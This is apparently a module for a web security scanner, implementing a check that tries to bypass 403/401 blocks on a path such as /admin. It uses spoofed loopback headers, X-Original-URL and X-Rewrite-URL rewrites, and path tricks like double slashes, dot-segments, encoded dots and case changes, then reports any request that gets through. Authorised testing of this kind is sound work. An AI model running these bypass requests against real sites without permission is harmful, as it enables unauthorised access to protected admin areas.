'use strict';

module.exports = {
  id: '403-bypass',
  name: '403 / 401 access-control bypass',
  category: 'Access control',
  severity: 'Med',
  description: 'Tries the header and path-normalisation tricks that make a proxy and an application disagree about which route was requested: X-Forwarded-For, X-Original-URL, X-Rewrite-URL, duplicate slashes, dot-segments and encoded characters.',
  tags: ['403', 'bypass', 'access-control', 'proxy'],
  params: [
    { name: 'path', label: 'Blocked path', default: '/admin', placeholder: '/admin' },
  ],
  async run(ctx) {
    const path = String(ctx.params.path || '/admin');
    const baseline = await ctx.http(path);
    ctx.log(`baseline ${path} → ${baseline.status}`);
    if (baseline.status !== 403 && baseline.status !== 401) {
      ctx.log('baseline is not blocked; nothing to bypass');
      return;
    }
    const variants = [
      { label: 'X-Forwarded-For loopback', url: path, headers: { 'X-Forwarded-For': '127.0.0.1' } },
      { label: 'X-Original-URL', url: '/', headers: { 'X-Original-URL': path } },
      { label: 'X-Rewrite-URL', url: '/', headers: { 'X-Rewrite-URL': path } },
      { label: 'X-Custom-IP-Authorization', url: path, headers: { 'X-Custom-IP-Authorization': '127.0.0.1' } },
      { label: 'double slash', url: `/${path.replace(/^\/+/, '')}`.replace(/^\//, '//') },
      { label: 'dot-segment', url: `${path}/..` },
      { label: 'encoded dot', url: path.replace(/^\//, '/%2e') },
      { label: 'trailing space', url: `${path}%20` },
      { label: 'json suffix', url: `${path}.json` },
      { label: 'case variation', url: path.replace('/admin', '/ADMIN') },
    ];
    for (const variant of variants) {
      const res = await ctx.http(variant.url, { headers: variant.headers || {} });
      if (!res.ok) continue;
      const body = String(res.body || '');
      const denied = res.status === 401 || res.status === 403 || /forbidden|access denied|not authorized/i.test(body);
      ctx.log(`${variant.label} → ${res.status}`);
      if (!denied && res.status >= 200 && res.status < 400) {
        ctx.finding({
          severity: /admin|dashboard|console|internal/i.test(body) ? 'High' : 'Med',
          title: `403 bypass via ${variant.label}`,
          endpoint: res.url,
          confidence: 'confirmed',
          evidence: {
            baseline: baseline.status,
            variant: variant.label,
            status: res.status,
            headers: variant.headers || {},
            sample: body.slice(0, 400),
          },
        });
        return;
      }
    }
  },
};
